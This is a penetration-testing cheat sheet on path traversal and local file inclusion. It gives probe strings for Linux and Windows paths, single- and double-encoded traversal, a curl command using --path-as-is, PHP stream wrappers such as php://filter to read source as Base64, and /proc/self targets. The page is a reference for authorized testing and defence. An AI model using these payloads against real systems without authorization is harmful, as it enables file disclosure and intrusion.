---
title: LFI & Path Traversal
description: >-
  Path normalization probes, platform-specific file targets, and PHP stream wrappers for file-read and inclusion contexts.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# LFI & Path Traversal

## LFI & Path Traversal — File Paths & PHP Wrappers

{% hint style="info" %}
**What is LFI & Path Traversal?**

Path traversal lets input escape an intended directory; local file inclusion lets an application include an unintended local file. A file-read endpoint may reveal bytes without executing them, while an include operation can evaluate supported content. Results depend on the filesystem, normalization steps, permissions, and the API opening the path.
{% endhint %}

<details open>

<summary>Relative & Absolute Paths</summary>

Use a small readable file with recognizable content. Traversal depth depends on the directory used as the application's base.

{% code title="Climb above a relative file directory" overflow="wrap" %}
```text
../../../../etc/hostname
```
{% endcode %}

{% code title="Compare a shallower traversal" overflow="wrap" %}
```text
../../etc/hostname
```
{% endcode %}

Test separately from deeper paths to locate the effective base directory.

{% code title="Try a Linux absolute path" overflow="wrap" %}
```text
/etc/hostname
```
{% endcode %}

{% code title="Try a Windows parent traversal" overflow="wrap" %}
```text
..\..\..\Windows\win.ini
```
{% endcode %}

{% code title="Try a Windows drive-qualified path" overflow="wrap" %}
```text
C:\Windows\win.ini
```
{% endcode %}

{% code title="Normalize redundant path components" overflow="wrap" %}
```text
./.././../etc/hostname
```
{% endcode %}

Different components may normalize paths before or after validation.

</details>

<details open>

<summary>Decoding & Separator Handling</summary>

Encoding only helps when an application or intermediary decodes it. Preserve the literal encoding in the request and compare raw responses.

{% code title="Encode dot segments and forward slashes" overflow="wrap" %}
```text
%2e%2e%2f%2e%2e%2fetc%2fhostname
```
{% endcode %}

{% code title="Test two decoding passes" overflow="wrap" %}
```text
%252e%252e%252f%252e%252e%252fetc%252fhostname
```
{% endcode %}

This becomes traversal only if decoding occurs twice.

{% code title="Encode Windows separators" overflow="wrap" %}
```text
%2e%2e%5c%2e%2e%5cWindows%5cwin.ini
```
{% endcode %}

{% code title="Compare mixed Windows separators" overflow="wrap" %}
```text
..\../..\../Windows/win.ini
```
{% endcode %}

Acceptance depends on the operating system and path library.

{% code title="Observe a removable dot segment in curl" overflow="wrap" %}
```bash
curl --path-as-is 'https://app.example/download/../../etc/hostname'
```
{% endcode %}

Without --path-as-is, curl can normalize URL path segments before sending them.

</details>

<details open>

<summary>PHP Stream Resources</summary>

Stream wrappers apply to PHP APIs that accept them. [PHP documents](https://www.php.net/manual/en/wrappers.php.php) php://filter as a stream transformation; it is not itself an execution primitive.

{% code title="Return a PHP file as Base64 source" overflow="wrap" %}
```text
php://filter/read=convert.base64-encode/resource=index.php
```
{% endcode %}

{% code title="Return a text file through the same wrapper" overflow="wrap" %}
```text
php://filter/read=convert.base64-encode/resource=/etc/hostname
```
{% endcode %}

{% code title="Read the raw request body" overflow="wrap" %}
```text
php://input
```
{% endcode %}

With an include sink this needs compatible configuration; ordinary file-reading APIs return body bytes instead.

{% code title="Use the file wrapper explicitly" overflow="wrap" %}
```text
file:///etc/hostname
```
{% endcode %}

</details>

<details open>

<summary>Response Interpretation</summary>

Match file content, not only status codes. The targets below are Linux-specific and require the application's user to have read access.

{% code title="Identify the current process command line" overflow="wrap" %}
```text
/proc/self/cmdline
```
{% endcode %}

Returned bytes may contain NUL separators.

{% code title="Inspect process mapping information" overflow="wrap" %}
```text
/proc/self/maps
```
{% endcode %}

Useful for identifying a process and library paths; availability depends on procfs.

{% code title="Observe an appended extension" overflow="wrap" %}
```text
../../../../etc/hostname.txt
```
{% endcode %}

If the application appends .txt, changing traversal depth will not remove that suffix. NUL-byte truncation is a legacy behaviour, not a general modern workaround.

</details>

